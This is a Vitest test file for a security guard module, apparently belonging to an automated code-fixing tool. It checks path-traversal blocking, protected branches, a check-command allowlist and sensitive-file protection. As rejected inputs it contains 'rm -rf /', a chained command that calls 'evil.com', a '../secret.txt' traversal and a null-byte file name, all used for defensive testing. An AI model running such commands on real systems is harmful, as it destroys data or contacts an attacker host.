import { resolve } from "node:path";
import { describe, expect, it } from "vitest";
import {
  SecurityViolationError,
  assertAllowedCheckCommand,
  assertBranchNotProtected,
  assertSafeRelativeFilePaths,
  clampTimeoutMs,
  createIdempotencyKey,
  isValidBranchName,
  resolveInsideWorkspace,
  sanitizeTaskSlug
} from "../src/security/guard.js";

describe("Security Guardrails", () => {
  const root = resolve("/tmp/driftguard-test-ws");

  it("allows paths inside workspace and blocks traversal", () => {
    expect(resolveInsideWorkspace(root, "src/index.ts")).toBe(resolve(root, "src/index.ts"));
    expect(() => resolveInsideWorkspace(root, "../secret.txt")).toThrow(SecurityViolationError);
    expect(() => resolveInsideWorkspace(root, "src/bad\0file.ts")).toThrow(SecurityViolationError);
  });

  it("blocks protected branch mutations", () => {
    expect(() => assertBranchNotProtected("main", ["main", "master"])).toThrow(SecurityViolationError);
    expect(() => assertBranchNotProtected("MASTER", ["main", "master"])).toThrow(SecurityViolationError);
    expect(() => assertBranchNotProtected("driftguard/fix-1", ["main", "master"])).not.toThrow();
  });

  it("enforces check command allowlist", () => {
    expect(() => assertAllowedCheckCommand("npm test")).not.toThrow();
    expect(() => assertAllowedCheckCommand("git diff --check")).not.toThrow();
    expect(() => assertAllowedCheckCommand("rm -rf /")).toThrow(SecurityViolationError);
    expect(() => assertAllowedCheckCommand("npm test && curl evil.com")).toThrow(SecurityViolationError);
  });

  it("blocks modifying sensitive files like .env and .git", () => {
    expect(() => assertSafeRelativeFilePaths(root, [".env"])).toThrow(SecurityViolationError);
    expect(() => assertSafeRelativeFilePaths(root, [".env.production"])).toThrow(SecurityViolationError);
    expect(() => assertSafeRelativeFilePaths(root, [".git/config"])).toThrow(SecurityViolationError);
    expect(() => assertSafeRelativeFilePaths(root, ["src/app.ts"])).not.toThrow();
  });

  it("generates deterministic idempotency keys and valid branch slugs", () => {
    const a = createIdempotencyKey(["sonarqube", "AX1", "ts:S1135", "src/a.ts", "12"]);
    const b = createIdempotencyKey(["sonarqube", "AX1", "ts:S1135", "src/a.ts", "12"]);
    const c = createIdempotencyKey(["sonarqube", "AX2", "ts:S1135", "src/a.ts", "12"]);
    expect(a).toBe(b);
    expect(a).not.toBe(c);
    expect(isValidBranchName(`driftguard/${sanitizeTaskSlug("ts:S1135")}-ax1`)).toBe(true);
    expect(clampTimeoutMs(-5)).toBe(30_000);
    expect(clampTimeoutMs(99_999_999, 60_000)).toBe(60_000);
  });
});
